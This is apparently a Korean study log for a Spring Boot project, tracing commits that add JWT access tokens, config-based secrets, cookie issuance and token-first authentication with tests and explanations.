Map<String, Object> parsedPayload = authTokenService.payload(accessToken);

assertThat(parsedPayload).containsAllEntriesOf(Map.of("id", memberUser1.getId(), "username", memberUser1.getUsername()));
assertThat(parsedPayload).containsOnlyKeys("id", "username");
assertThat(authTokenService.payload(accessToken + "x")).isNull();
```

**코드 읽기**
- **이제 토큰 → 회원 정보가 DB 없이** 나옵니다. 075 에서 `Rq.getActor` 가 이것을 씁니다.
- **왜 골라서 다시 담나?** 호출하는 쪽이 "클레임 이름이 `id` 인지, 숫자 타입이 뭔지"를 알 필요가 없게 하려는 것입니다. JWT 구조가 바뀌어도 이 메서드만 고치면 됩니다.
- **`(int)` 캐스팅이 안전한 이유**: 048 에서 `int` 로 넣었고, JSON 의 작은 정수는 `Integer` 로 돌아옵니다. 강사처럼 `long` 으로 넣었다면 꺼낼 때도 `Integer` 라 `(long)` 캐스팅은 `ClassCastException` 이 납니다.
- **같은 시크릿을 필드 하나로**: 만들 때와 검증할 때 키가 다르면 우리 토큰이 전부 무효가 됩니다. 아직 코드에 박혀 있다는 문제는 그대로 → 051

**남은 문제**
- 시크릿과 만료기간(1년)이 코드에 있다. 환경마다 바꿀 수 없고, 소스가 곧 시크릿이다. 액세스 토큰 1년은 너무 길다(60강: 15분~1시간) → 051

**확인**
- `./gradlew test` — 82개 통과 (t4 확장)

## 051 · 시크릿 키·만료기간을 설정 파일로

> 변경분: [`050...051`](https://github.com/zoek1211/auth/compare/050...051) · 강의 73강 · 강사 [`073`](https://github.com/jhs512/p-14181-2/tree/073)

시크릿과 만료기간을 코드에서 **설정 파일**로 옮깁니다. 만료는 1년 → **20분**.

**바꾼 점**
- [`application.yaml`](https://github.com/zoek1211/auth/blob/051/src/main/resources/application.yaml) — `custom.jwt.secretKey`, `custom.accessToken.expirationSeconds: "#{60*20}"`
- [`AuthTokenService`](https://github.com/zoek1211/auth/blob/051/src/main/java/com/back/domain/member/member/service/AuthTokenService.java) — 두 필드를 `@Value` 로
- [`AuthTokenServiceTest`](https://github.com/zoek1211/auth/blob/051/src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java) — 같은 `@Value` 로 읽기, **t6 (강의에 없음)** 만료 = 1200초, 시크릿 64바이트 이상, 액세스 토큰 `exp - iat = 1200`

**핵심 코드**

```yaml
# application.yaml (051)
custom:
  jwt:
    secretKey: abcdefghijklmnopqrstuvwxyz0123456789...   # 로컬 학습용 샘플. 운영은 환경 변수 등으로 덮어쓴다
  accessToken:
    expirationSeconds: "#{60*20}"                         # SpEL → 1200 (20분)
```

```java
// AuthTokenService (051)
@Value("${custom.accessToken.expirationSeconds}")
private int expireSeconds;

@Value("${custom.jwt.secretKey}")
private String secret;
```

```java
// AuthTokenServiceTest.t6 (051)
long iat = ((Number) claims.get("iat")).longValue();   // (int) 로 캐스팅했다가 ClassCastException — iat·exp 는 Long
long exp = ((Number) claims.get("exp")).longValue();
assertThat(exp - iat).isEqualTo(expireSeconds);         // 1200
```

**코드 읽기**
- **`custom.*`**: 스프링 부트가 쓰지 않는 이름공간에 앱 고유 설정을 둡니다. `${...}` 는 설정 값 자리표시자, `"#{60*20}"` 는 **SpEL 식**이라 `@Value` 가 계산해서 `1200` 을 넣습니다. ("60*20" 이 "20분"으로 읽히게 하려는 것)
- **`@Value` 필드는 final 이 아니다**: 스프링이 객체를 만든 **뒤에** 필드에 값을 넣기 때문입니다. (생성자 파라미터에 `@Value` 를 붙이면 final 도 가능합니다)
- **20분인 이유** (60강): JWT 는 발급 후 서버가 폐기할 수 없습니다. 탈취돼도 피해 시간이 짧도록 수명을 짧게 합니다. 만료되면? apiKey(리프레시 토큰 역할)로 인증 — 075.
- **시크릿은 여전히 저장소 안**에 있습니다. 강의 방식대로 두었고, 이 값은 로컬 샘플입니다. 운영에서는 같은 키를 환경 변수(`CUSTOM_JWT_SECRETKEY`)나 비밀 저장소로 덮어써야 합니다. (SPEC-V4 Open Question 3)
- **테스트에서 만난 함정**: `id` 는 `(int)` 로 꺼내지는데 `iat`·`exp` 는 `Long` 입니다. 처음에 `(int) claims.get("iat")` 로 썼다가 `ClassCastException` 으로 실패했습니다.
  숫자 클레임은 `Number` 로 받아 `longValue()`/`intValue()` 하는 편이 안전합니다. (`AuthTokenService.payload` 의 `(int)` 는 048 에서 직접 int 로 넣은 `id` 라서 괜찮습니다)
- 강사 키(`...0123456789` × 3, 108바이트)는 테스트의 하드코딩 키와 다릅니다. 테스트가 서비스와 **같은 설정 값**을 읽으니 어느 키든 상관없습니다.

**남은 문제**
- 액세스 토큰을 만들 수는 있지만 아직 아무에게도 주지 않는다 → 052 (로그인 응답·쿠키)

**확인**
- `./gradlew test` — 83개 통과 (t6 추가)
- bootRun 정상 기동 (`@Value` 해석 실패 없음), `Bearer user1` → 200-1

## 052 · 로그인 시 accessToken 발급, 로그아웃 시 삭제

> 변경분: [`051...052`](https://github.com/zoek1211/auth/compare/051...052) · 강의 74강 · 강사 [`074`](https://github.com/jhs512/p-14181-2/tree/074), [`074-2`](https://github.com/jhs512/p-14181-2/tree/074-2)

로그인할 때 액세스 토큰도 발급합니다. 응답 본문(`data.accessToken`, 앱용)과 쿠키(`accessToken`, 브라우저용) 둘 다로 주고, 로그아웃은 두 쿠키를 모두 지웁니다.
**apiKey 는 앞으로도 계속** 함께 줍니다. (인증에 쓰는 것은 053)

**바꾼 점**
- [`ApiV1MemberController`](https://github.com/zoek1211/auth/blob/052/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java)
  - `MemberLoginResBody` 에 `accessToken`
  - `login` — `memberService.genAccessToken(member)` → 본문 + `rq.setCookie("accessToken", ...)`
  - `logout` — `rq.deleteCookie("accessToken")` 추가
- [`MemberService`](https://github.com/zoek1211/auth/blob/052/src/main/java/com/back/domain/member/member/service/MemberService.java) — `AuthTokenService` 주입, `genAccessToken(member)` 위임
- [`AuthTokenService`](https://github.com/zoek1211/auth/blob/052/src/main/java/com/back/domain/member/member/service/AuthTokenService.java) — `genAccessToken`, `payload` 에서 `public` 제거 (package-private)
- 테스트: 로그인 t4(본문·쿠키 accessToken, **같은 토큰이고 user1 의 payload**), 실패 t5·t6(accessToken 쿠키 없음), 로그아웃 t16(accessToken 쿠키 삭제)
- Postman: 로그인이 콜렉션 변수 `accessToken` 저장 + 쿠키 확인, 로그아웃이 변수 비우기 + accessToken 쿠키 삭제 확인

**핵심 코드**

```java
// ApiV1MemberController.login (052)
String accessToken = memberService.genAccessToken(member);   // DB 에 저장하지 않는다 (서명만으로 검증)

rq.setCookie("apiKey", member.getApiKey());
rq.setCookie("accessToken", accessToken);                    // 같은 규칙: Path=/, HttpOnly

return new RsData<>("200-1", "%s님 환영합니다.".formatted(member.getName()),
        new MemberLoginResBody(new MemberDto(member), member.getApiKey(), accessToken));
```

```java
// MemberService (052) — 컨트롤러는 AuthTokenService 를 모른다
private final AuthTokenService authTokenService;

public String genAccessToken(Member member) {
    return authTokenService.genAccessToken(member);
}

// AuthTokenService (052) — public 을 떼서 같은 패키지(MemberService)만 호출 가능
String genAccessToken(Member member) { ... }
```

**실행 확인**

![로그인: Set-Cookie apiKey·accessToken, 본문 accessToken, payload id 3·username user1·exp-iat 1200 / 로그아웃: 두 쿠키 삭제](docs/images/curl-login-access-token.png)

**코드 읽기**
- **package-private 으로 설계 강제** (074-2): 65강의 "AuthTokenService 는 MemberService 만 쓴다"를 말로만 두면 누군가 컨트롤러에서 바로 부릅니다. `public` 을 떼면 **다른 패키지에서는 컴파일 에러** — 규칙을 컴파일러가 지킵니다.
  테스트(`AuthTokenServiceTest`)는 같은 패키지라 그대로 부를 수 있습니다.
- **로그인마다 새 토큰**: apiKey 는 회원마다 하나(DB)지만, 액세스 토큰은 로그인할 때마다 새로 만들고 저장하지 않습니다. 이전 토큰도 만료 전까지는 유효합니다(폐기 불가, 60강).
- **로그인은 여전히 `readOnly` 트랜잭션**: 토큰을 DB 에 쓰지 않기 때문입니다.
- **강사 테스트의 작은 실수**: `074` 의 로그인 테스트는 accessToken 쿠키를 검사하는 마지막 줄이 `apiKeyCookie.isHttpOnly()` 입니다. 이 저장소는 `accessTokenCookie` 로 바로잡았습니다.
- 아직 서버는 accessToken 을 **받아도 쓰지 않습니다**. 지금 브라우저는 쿠키 두 개를 보내지만 인증은 apiKey 로만 합니다. → 053

**남은 문제**
- `Rq.getActor` 가 accessToken 을 보지 않는다. 여전히 요청마다 apiKey 로 SELECT → 053

**확인**
- `./gradlew test` — 83개 통과 (기존 로그인·로그아웃 테스트 확장)
- Postman CLI 2회 연속 — requests 21 · assertions 25 · failed 0

## 053 · getActor: accessToken 우선, apiKey 필수

> 변경분: [`052...053`](https://github.com/zoek1211/auth/compare/052...053) · 강의 75강 · 강사 [`075`](https://github.com/jhs512/p-14181-2/tree/075)

이제 인증할 때 액세스 토큰을 **먼저** 봅니다. 유효하면 그 회원, 아니면(없음·만료·위조) apiKey 로. **apiKey 는 필수, accessToken 은 선택**입니다.

**바꾼 점**
- [`Rq.getActor`](https://github.com/zoek1211/auth/blob/053/src/main/java/com/back/global/rq/Rq.java)
  - 헤더: `Bearer {apiKey} {accessToken}` 을 `split(" ", 3)` 으로
  - 쿠키: `apiKey` + `accessToken`
  - accessToken 이 유효하면 payload 의 `id` 로 회원(`findById`, 임시), 아니면 `findByApiKey`
- [`MemberService`](https://github.com/zoek1211/auth/blob/053/src/main/java/com/back/domain/member/member/service/MemberService.java) — `payload(accessToken)`, `findById(id)`
- 테스트 5개 (t18~t22): 틀린 apiKey + 유효 토큰 → 토큰 주인 / 둘 다 유효 → 토큰이 이김 / 만료·엉망 토큰 → apiKey / 만료 + 틀린 apiKey → 401-3 / 쿠키 두 개·토큰 쿠키만(401-1) / 로그인 쿠키 그대로
- Postman: `내 정보 - accessToken 우선 (75강)` — `Bearer wrong-api-key {{accessToken}}` → 200 유저1, "인증 없음" 요청은 accessToken 쿠키도 지운다

**핵심 코드**

```java
// Rq.getActor (053)
if (!headerAuthorization.isBlank()) {
    if (!headerAuthorization.startsWith("Bearer "))
        throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

    String[] headerAuthorizationBits = headerAuthorization.split(" ", 3);   // [Bearer, apiKey, accessToken?]
    apiKey = headerAuthorizationBits[1];
    accessToken = headerAuthorizationBits.length == 3 ? headerAuthorizationBits[2] : "";
} else {
    apiKey = getCookieValue("apiKey", "");
    accessToken = getCookieValue("accessToken", "");
}

if (apiKey.isBlank())                                    // apiKey 필수 — 토큰만 있어도 401-1
    throw new ServiceException("401-1", "로그인 후 이용해주세요.");

Member member = null;

if (!accessToken.isBlank()) {                            // accessToken 우선
    Map<String, Object> payload = memberService.payload(accessToken);   // 위조·만료 → null
    if (payload != null) {
        int id = (int) payload.get("id");
        member = memberService.findById(id).orElse(null);  // 임시: 아직 SELECT (76강 이후 제거)
    }
}

if (member == null) {                                    // 토큰이 없거나 무효 → apiKey (리프레시 토큰 역할)
    member = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
}
```

**판단 흐름**

```
Authorization 헤더? ─ 있음 ─ "Bearer " 로 시작? ─ 아니오 → 401-2
      │                         └ 예 → split(" ", 3) → apiKey, accessToken(없으면 "")
      └ 없음 → 쿠키 apiKey, accessToken
apiKey 비었나? ─ 예 → 401-1
accessToken 유효? ─ 예 → payload.id 로 회원 (찾으면 끝)
      └ 아니오(없음·만료·위조) → apiKey 로 회원 ─ 없음 → 401-3
```

**실행 확인** — 서버 로그의 SQL 을 함께 보면 어느 길로 인증했는지 보입니다 (만료 토큰은 같은 시크릿으로 `exp` 를 60초 전으로 만든 것)

![Bearer user1 → api_key SELECT / Bearer user1 $T → id SELECT / 틀린 apiKey + $T → 200 / user2 + 만료 토큰 → user2 / 쿠키 accessToken 만 → 401-1](docs/images/curl-access-token-priority.png)

**코드 읽기**
- **`split(" ", 3)` 의 limit**: limit 을 주면 ① 최대 3조각까지만 나누고 ② **끝의 빈 조각도 남깁니다.** `"Bearer "` → `[Bearer, ""]` 라서 `[1]` 이 안전하게 빈 문자열(→ 401-1).
  limit 없는 `split(" ")` 은 끝의 빈 조각을 버려서 `[Bearer]` → `[1]` 에서 `ArrayIndexOutOfBoundsException`(500) 이 납니다.
- **apiKey 를 필수로 둔 이유**: 액세스 토큰은 20분이면 만료됩니다. 그때 클라이언트가 다시 로그인하지 않아도 되도록 apiKey(리프레시 토큰 역할)가 **항상 함께** 와야 합니다. 그 약속을 서버가 강제하는 것이 401-1 입니다.
- **유효한 토큰이 있으면 apiKey 는 DB 로 확인하지 않습니다**(t18). 틀린 apiKey 를 보내도 통과합니다. 토큰이 이미 "우리가 발급한 user1" 을 증명하기 때문입니다.
- **만료·위조 토큰은 에러가 아니라 "없는 것"으로** 취급합니다(`payload == null`). 그래서 apiKey 로 자연스럽게 넘어갑니다(t20). 이 덕분에 브라우저는 20분이 지나도 계속 쓸 수 있습니다.
- **아직 SELECT 는 그대로**: apiKey SELECT 가 id SELECT 로 바뀌었을 뿐 횟수는 같습니다(위 캡처). 강사도 "임시코드" 라고 적어 둔 부분이고, payload 만으로 회원 객체를 만드는 것은 76강 이후입니다.
- **헤더가 있으면 쿠키는 보지 않는다**(51강)는 규칙은 그대로라, Postman 의 새 요청은 쿠키 저장소에 user1 쿠키가 있어도 **헤더의 토큰 덕분에** 200 입니다.

**남은 문제** (다음 구간)
- 유효한 토큰이 있어도 `findById` 로 SELECT 한다 → payload(id, username)로 회원 객체 만들기
- 만료된 토큰을 apiKey 로 대신 인증할 뿐, **새 액세스 토큰을 다시 발급**하지 않는다 → 이후 요청도 계속 apiKey SELECT

**확인**
- `./gradlew test` — 88개 통과 (5개 추가)
- Postman CLI 2회 연속 — requests 22 · assertions 26 · failed 0
- bootRun → curl 5가지 경로 + SQL 로그 (위 캡처)

## 054 · 정리: V4 강의 코드와 다른 점

> 변경분: [`053...054`](https://github.com/zoek1211/auth/compare/053...054)

강사 저장소 [`075`](https://github.com/jhs512/p-14181-2/tree/075) 와 이 저장소 [`053`](https://github.com/zoek1211/auth/tree/053) 의 메인 코드(`Rq`, `Ut`, `AppConfig`, `AuthTokenService`, `MemberService`, 회원 컨트롤러, `BaseInitData`, `SpringDocConfig`)를 주석·import 를 빼고 비교했습니다.
**동작은 같습니다.** URL, 헤더 형식(`Bearer {apiKey} {accessToken}`), accessToken 우선·apiKey 필수 규칙, resultCode, msg, 응답 필드, 쿠키 이름·속성, 설정 키가 일치하고, 다른 곳은 아래 표가 전부입니다.

> 태그 번호 주의: 이 저장소 태그(`041`~`053`)는 **커밋 일련번호**, 강사 태그(`053`~`075`)는 **강의 번호**입니다.

| 구분 | 강사 코드 (`053`~`075`) | 이 저장소 (`041`~`053`) |
|---|---|---|
| 53강 샘플 apiKey | 회원마다 `modifyApiKey` 한 줄씩 | `List.of(join...)` + `forEach` (변경 감지 주석) |
| 54강 `BaseInitData` | admin~user3 은 조건 없는 줄 + `if (isNotProd)` 줄이 **둘 다** 남음 → 운영에서도 바뀜 | 조건부 한 곳만 |
| 54강 `AppConfig.isTest()` | `!environment.matchesProfiles("test")` (이름과 반대) | `matchesProfiles("test")` + **`AppConfigTest`** 로 고정 |
| 54강 prod 확인 | (설명) | bootRun dev/prod 비교 캡처. prod 컨텍스트 테스트는 static 필드 오염 때문에 두지 않음 |
| 55강 커밋 | 테스트(`055`) → 구현(`055-2`) | 커밋 하나 + **로그인→로그아웃→빈 쿠키 401-1** 흐름 테스트(t17) |
| 55강 `Set-Cookie` | 강의 화면 `Max-Age=0` | Tomcat 이 `Expires=Thu, 01 Jan 1970` 으로 씀 → Postman 테스트는 둘 다 허용 (처음 실패 후 수정) |
| 57강 | `@SecurityScheme` + `@SecurityRequirement` | 같음 + **`SpringDocConfigTest`** (`/v3/api-docs/apiV1` 의 securitySchemes, security) |
| 59강 | 테스트 변경 없음 | **`RqTest` t7** — 044 코드에서 먼저 실패 확인 후 리팩토링 (`setCookie(null)` → 삭제) |
| 66강 `Ut.jwt` 키 | `secret.getBytes()` | `getBytes(StandardCharsets.UTF_8)` |
| 68강 payload `id` | `long id = member.getId()` | `int id` (엔티티 id 가 int, JSON 숫자는 Integer 로 돌아옴) |
| 70~71강 | `isValid`·`payload` 가 각자 파싱, `catch (Exception e)` | `isValid` = `payload != null`, `catch (JwtException \| IllegalArgumentException e)` |
| 69~71강 테스트 | 정상 토큰만 | + **t5** 다른 키 서명 / payload 바꿔치기 / 만료(-1초) / 형식 오류 / 빈 값 / null |
| 72강 테스트 | `containsAllEntriesOf` | + `containsOnlyKeys("id","username")`, 깨진 토큰 null |
| 73강 테스트 | `@Value` 로 읽기 | + **t6** 만료 1200초, 시크릿 ≥ 64바이트, `exp - iat == 1200` (`iat`·`exp` 는 Long — 처음 `(int)` 로 실패) |
| 74강 테스트 | accessToken 쿠키 HttpOnly 검사 줄이 `apiKeyCookie` 를 다시 봄 | `accessTokenCookie` 로 바로잡음 + 본문 토큰 == 쿠키 토큰, payload 가 user1 |
| 75강 테스트 | 없음 | **t18~t22**: 틀린 apiKey + 유효 토큰, 토큰이 apiKey 를 이김, 만료·엉망 토큰 → apiKey, 토큰 쿠키만 401-1, 로그인 쿠키 2개 그대로 |
| 60~63·67강 (이론) | 코드 없음 | README 3부 이론 섹션 + **매 요청 SELECT 로그 캡처**, 67강 SQL 횟수 표, 053 의 SQL 로그로 경로 확인 |
| 56강 (Swagger 쿠키) | (화면 설명) | Swagger UI 로그아웃 캡처 + Response headers 에 set-cookie 가 안 보이는 이유 |
| Postman | (GUI 설명) | `로그아웃` 폴더(맨 끝), 로그인이 `accessToken` 변수 저장, `accessToken 우선` 요청, 인증 없음 요청이 accessToken 쿠키도 삭제 |
| 주석 | 거의 없음 | 강의 번호와 이유(static 주입, 쿠키 삭제 조건, 서명 검증, package-private, split limit, 임시 SELECT) |

**계획 체크**: [`tasks/plan-v4.md`](tasks/plan-v4.md) 모두 완료 (push 는 요청 시)

**테스트 수 변화**: 70 (039) → 72 (041) → 73 (042) → 75 (043) → 76 (044) → 77 (045) → 79 (046) → 80 (047) → 81 (048) → 82 (049) → 82 (050) → 83 (051) → 83 (052) → **88 (053)**

**Postman CLI**: requests 19 · assertions 20 (V3 끝) → 21 · 23 (043) → 21 · 25 (052) → **requests 22 · assertions 26 · failed 0** (053, 2회 연속 실행)

**범위 밖 (후속 강의)**: 유효한 액세스 토큰이면 DB 조회 없이 회원 객체 만들기(75강의 `findById` 임시 코드 제거), 만료 시 apiKey 로 **새 액세스 토큰 재발급**,
쿠키 `Secure`·`SameSite`·영구 쿠키, 운영 시크릿 관리(환경 변수), 비밀번호 암호화, Spring Security

# V5 · Part A — 액세스 토큰 고속 인증 · 재발급 (76~89강)

> 스펙: [`SPEC-V5.md`](SPEC-V5.md) · 계획: [`tasks/plan-v5.md`](tasks/plan-v5.md) · 이슈 #44~#50

## 3부 계속 · 지금까지의 JWT 와 리프레시 토큰 (76~80강)

코드 변경이 없는 설명 강의입니다. Part A 에서 할 일의 "왜" 가 여기 다 있습니다.

**76강 — JWT 정리**

| 말 | 뜻 |
|---|---|
| accessToken | = JWT. 회원 `id`(와 `username`)가 들어 있다 |
| 서명 | `HMAC(정보, 시크릿 키)` — 위조방지코드 |
| JWT | `base64(헤더).base64(정보).서명` |
| JWT 인증 | `검증(JWT, 시크릿 키)` → ① 성공: claims 를 **믿어도 된다**(우리 키로 서명했으니까) ② 실패: 위조 ③ 실패: 만료 |

> 핵심은 ①: 검증에 성공한 payload 의 `id` 는 **DB 에 물어보지 않아도 믿을 수 있는 정보**입니다. Part A 는 이 사실을 끝까지 이용합니다.

**77강 — 액세스 토큰은 탈취당하면 답이 없다 → 만료를 짧게**
- 액세스 토큰을 만료 전에 폐기하려면 "블랙리스트" 를 만들어 **매 요청마다 DB 에서** 확인해야 합니다.
- 그러면 "DB 없이 빠른 인증" 이라는 장점이 사라집니다. → 폐기하지 않고 **수명을 짧게**(20분) 잡아 자연스럽게 못 쓰게 만듭니다.

**78강 — 리프레시 토큰이 필요한 이유**
- 20분마다 다시 로그인하면 불편합니다. → 만료가 길고(또는 없고) **서버(DB)에도 저장된** 리프레시 토큰으로 새 액세스 토큰을 받습니다.
- 이 저장소에서 리프레시 토큰 역할은 **apiKey** 입니다(60강).
- 퀴즈(액세스 5분, 리프레시 20분, 1초에 1번 요청): 리프레시 토큰 **4번**(5·10·15·20분), 최대 로그인 유지 **25분**, 액세스 토큰 사용 **1,500번**.

**79강 — 정석 방법 vs 강사 방법**

| | 정석 | 강사(이 저장소) |
|---|---|---|
| 리프레시 토큰 만료 | 있음 | **없음** (apiKey 는 영구) |
| 갱신 | 액세스 토큰 갱신 때 리프레시 토큰도 새로 | 액세스 토큰만 새로 |
| 동시 요청 | 여러 요청이 동시에 갱신하면 꼬일 수 있음 | 꼬이지 않음 |
| 보안 / 난이도 | 더 좋음 / 어려움 | 실무에 충분 / 쉬움 |

**80강 — 최대한 액세스 토큰을 쓰자**

| | 액세스 토큰 | 리프레시 토큰(apiKey) |
|---|---|---|
| 저장 | 클라이언트만 | 서버(DB) + 클라이언트 |
| 검증 속도 | 나노초 (서명 계산만) | 밀리초~수십 밀리초 (DB 조회) |

→ 요청의 대부분은 액세스 토큰으로 처리되고, apiKey 는 **토큰이 만료됐을 때만** DB 를 거치는 것이 목표입니다.
지금(V4 끝)은 토큰이 유효해도 `findById` 를 하므로, 아직 목표에 못 미칩니다 → 057.

## 056 · accessToken 이 유효하면 apiKey 가 틀려도 글 작성 성공

> 변경분: [`055...056`](https://github.com/zoek1211/auth/compare/055...056) · 강의 81강 · 강사 [`081`](https://github.com/jhs512/p-14181-2/tree/081)

75강(053)에서 만든 "accessToken 우선" 규칙을 **글 작성**에서도 확인하는 테스트입니다. 코드 변경은 없습니다.

**바꾼 점**
- [`ApiV1PostControllerTest`](https://github.com/zoek1211/auth/blob/056/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java)
  - t23: 헤더 `Bearer wrong-api-key {user1 토큰}` → 201-1, 작성자 = user1
  - t24: 쿠키 `apiKey=wrong-api-key` + `accessToken={user1 토큰}` → 201-1

**핵심 코드**

```java
// ApiV1PostControllerTest.t23 (056)
String actorAccessToken = memberService.genAccessToken(actor);   // 로그인 때와 같은 방법으로 만든 진짜 토큰

mvc.perform(
        post("/api/v1/posts")
                // apiKey 자리는 아무 값 — 토큰이 "우리가 발급한 user1" 을 이미 증명한다
                .header("Authorization", "Bearer wrong-api-key " + actorAccessToken)
                ...
)
.andExpect(status().isCreated())
.andExpect(jsonPath("$.data.authorId").value(actor.getId()));
```

**코드 읽기**
- **apiKey 가 틀렸는데 통과해도 되나?** 됩니다. 토큰 서명은 우리 시크릿 키로만 만들 수 있으므로, 검증에 성공한 순간 "이 요청은 user1" 이 증명됩니다(76강 ①).
  apiKey 는 토큰이 **무효일 때** 쓰는 예비 수단(리프레시 토큰)이라, 토큰이 유효하면 확인할 이유가 없습니다.
- 그래도 apiKey 칸을 **비우면** 401-1 입니다(75강 "apiKey 필수"). "만료되면 대신 쓸 키를 항상 함께 보내라" 는 약속이라서, 값이 맞는지와는 별개입니다.
- 053 의 t18(내 정보)과 같은 규칙을 **글 작성**에서도 확인한 것입니다. `getActor` 한 곳에서 인증하므로(33강) 컨트롤러가 달라도 결과가 같습니다.

**남은 문제** — 지금은 토큰이 유효해도 `findById` 로 SELECT 합니다. apiKey SELECT 가 id SELECT 로 바뀌었을 뿐입니다 → 057

**확인**
- `./gradlew test` — 90개 통과 (2개 추가)

## 057 · DB 조회 없이 accessToken 으로 회원 객체 생성

> 변경분: [`056...057`](https://github.com/zoek1211/auth/compare/056...057) · 강의 82~84강 · 강사 [`084`](https://github.com/jhs512/p-14181-2/tree/084), [`084-2`](https://github.com/jhs512/p-14181-2/tree/084-2)

82강: 토큰 인증에서도 `findById` 가 실행되고 있다 → 84강: payload 의 `id`·`username` 으로 **회원 객체를 직접 만든다.** 이제 유효한 토큰이면 인증에 SQL 이 한 번도 실행되지 않습니다.

**바꾼 점**
- [`Member`](https://github.com/zoek1211/auth/blob/057/src/main/java/com/back/domain/member/member/entity/Member.java) — 생성자 `Member(int id, String username)` (DB 를 거치지 않는 "신분증 사본")
- [`BaseEntity`](https://github.com/zoek1211/auth/blob/057/src/main/java/com/back/global/jpa/entity/BaseEntity.java) — `id` 에 `@Setter(PROTECTED)` (084: 필드를 protected → 084-2: 필드는 private, 세터만 protected)
- [`Rq.getActor`](https://github.com/zoek1211/auth/blob/057/src/main/java/com/back/global/rq/Rq.java) — `findById(id)` → `new Member(id, username)`
- 테스트
  - `RqTest` t8: DB 에 **없는** 회원(id 999999)의 토큰도 통과 → DB 를 조회하지 않았다는 증거
  - 회원 t23 · 글 t23: **남은 문제 재현** — 토큰으로 인증하면 내 정보의 `name`·`createDate`, 글 작성 응답의 `authorName` 이 null
  - 회원 t18·t19·t21·t22: "누구인지" 를 `name` 대신 `id` 로 확인 (이 시점의 계약, 059 에서 이름도 다시 확인)

**핵심 코드**

```java
// Rq.getActor (057)
if (payload != null) {
    int id = (int) payload.get("id");
    String username = (String) payload.get("username");

    // 84강: findById 없이 바로 객체 → 유효한 토큰이면 인증에 SQL 0회
    member = new Member(id, username);
}

// Member (057)
public Member(int id, String username) {
    setId(id);              // BaseEntity 의 @Setter(PROTECTED) — 자식만 쓸 수 있다
    this.username = username;
}
```

**실행 확인** — 같은 user1 인데 apiKey 로 오면 SELECT 1번, 토큰으로 오면 0번

![apiKey → select member where api_key / 토큰 → SQL 없음, name null / 글 작성 → insert post 만, authorName null](docs/images/curl-token-no-select.png)

**코드 읽기**
- **왜 믿어도 되나?** 서명 검증에 성공한 payload 는 우리 시크릿 키로만 만들 수 있습니다(76강). DB 에 "정말 3번 회원이 user1 이냐" 고 물을 필요가 없습니다.
  RqTest t8 은 이것을 극단적으로 보여 줍니다: DB 에 없는 999999번 회원도 토큰만 맞으면 통과합니다. (그러니 **시크릿 키가 새면 끝**입니다)
- **영속 상태가 아닌 엔티티**: `new Member(id, username)` 은 JPA 가 모르는 객체입니다. 그래도 글을 저장할 수 있는 이유는 Hibernate 가 id 가 0 이 아닌 객체를
  "DB 에 이미 있는(detached) 회원" 으로 보고, `post.author_id` 에 **id 만** 쓰기 때문입니다.
- **같은 트랜잭션 함정** (글 t23): 저장 직후 같은 영속성 컨텍스트에서 글을 다시 읽으면 author 는 여전히 "이름 없는 사본" 입니다.
  `em.flush(); em.clear();` 로 1차 캐시를 비우고 다시 읽어야 DB 의 진짜 회원(이름 있음)이 나옵니다. 테스트에 이 과정을 그대로 남겨 두었습니다.
- **084 → 084-2**: 처음엔 `BaseEntity.id` 필드를 `protected` 로 열었습니다. 그러면 모든 자식이 아무 데서나 `id = ...` 를 쓸 수 있습니다.
  필드는 `private` 로 되돌리고 **세터만** `protected` 로 열면, "id 를 바꾸는 곳" 이 `setId` 호출로 드러나 검색할 수 있습니다.
- **83강(트랜잭션 중첩)**: `@Transactional` 메서드가 다른 `@Transactional` 메서드를 불러도 실제 트랜잭션은 **가장 바깥 하나**이고, 영속성 컨텍스트도 그 트랜잭션과 생사를 같이합니다.
  위 "같은 트랜잭션 함정" 이 생기는 이유가 이것입니다(테스트 메서드의 `@Transactional` 이 컨트롤러·서비스까지 감쌈).

**남은 문제** (위 캡처의 null 들)
- 글 작성 응답의 `authorName` 이 null → 058
- 내 정보의 `name`·`createDate` 가 null → 059(이름), 060(가입일)

**확인**
- `./gradlew test` — 92개 통과 (2개 추가, 6개는 이 시점 계약에 맞게 수정)
- bootRun → curl + SQL 로그 (위 캡처)

## 058 · 글 작성 응답의 작성자 이름 — findById (임시)

> 변경분: [`057...058`](https://github.com/zoek1211/auth/compare/057...058) · 강의 85강 · 강사 [`085`](https://github.com/jhs512/p-14181-2/tree/085)

057 의 남은 문제 중 하나: 토큰으로 글을 쓰면 응답의 `authorName` 이 null. 가장 쉬운 해결은 **DB 에서 진짜 회원을 다시 찾는 것**입니다.

**바꾼 점**
- [`ApiV1PostController.write`](https://github.com/zoek1211/auth/blob/058/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java) —
  `rq.getActor()` → `memberService.findById(rq.getActor().getId()).get()`
- 글 t23·t24: `authorName` null → `유저1`

**핵심 코드**

```java
// ApiV1PostController.write (058)
// 토큰으로 인증하면 rq.getActor() 는 id·username 만 있는 "사본" → 이름을 채우려고 DB 의 진짜 회원을 다시 찾는다 (임시)
Member actor = memberService.findById(rq.getActor().getId()).get();
```

**실행 확인**

![토큰으로 글 작성 → select member where id=? 후 insert post, authorName 채워짐](docs/images/curl-write-find-by-id.png)

**코드 읽기 — 85강: 그럼 JWT 에 정보를 많이 넣으면 되지 않나?**
- 쿠키는 **모든 요청에 자동으로** 실립니다(44강). 토큰에 claims 를 많이 넣을수록 글 목록 조회, 이미지 요청처럼 **인증과 상관없는 요청까지** 무거워집니다.
- 그래서 "필요한 것만" 넣어야 합니다. 어디까지가 "필요한 것" 인지가 86강의 주제입니다.

**남은 문제** — 84강에서 없앤 회원 SELECT 가 글 작성에서 (id 로) 다시 생겼습니다 → 059

**확인**
- `./gradlew test` — 92개 통과
- bootRun → curl (위 캡처)

## 059 · JWT claims 에 name 추가, 글 작성은 다시 rq.getActor() 만

> 변경분: [`058...059`](https://github.com/zoek1211/auth/compare/058...059) · 강의 86강 · 강사 [`086`](https://github.com/jhs512/p-14181-2/tree/086), [`086-2`](https://github.com/jhs512/p-14181-2/tree/086-2), [`086-3`](https://github.com/jhs512/p-14181-2/tree/086-3)

작성자 이름은 글·댓글 응답마다 필요합니다. 매번 `findById`(058) 하느니 **토큰에 `name` 을 넣는 것이 가성비가 좋다**는 것이 86강의 결론입니다.

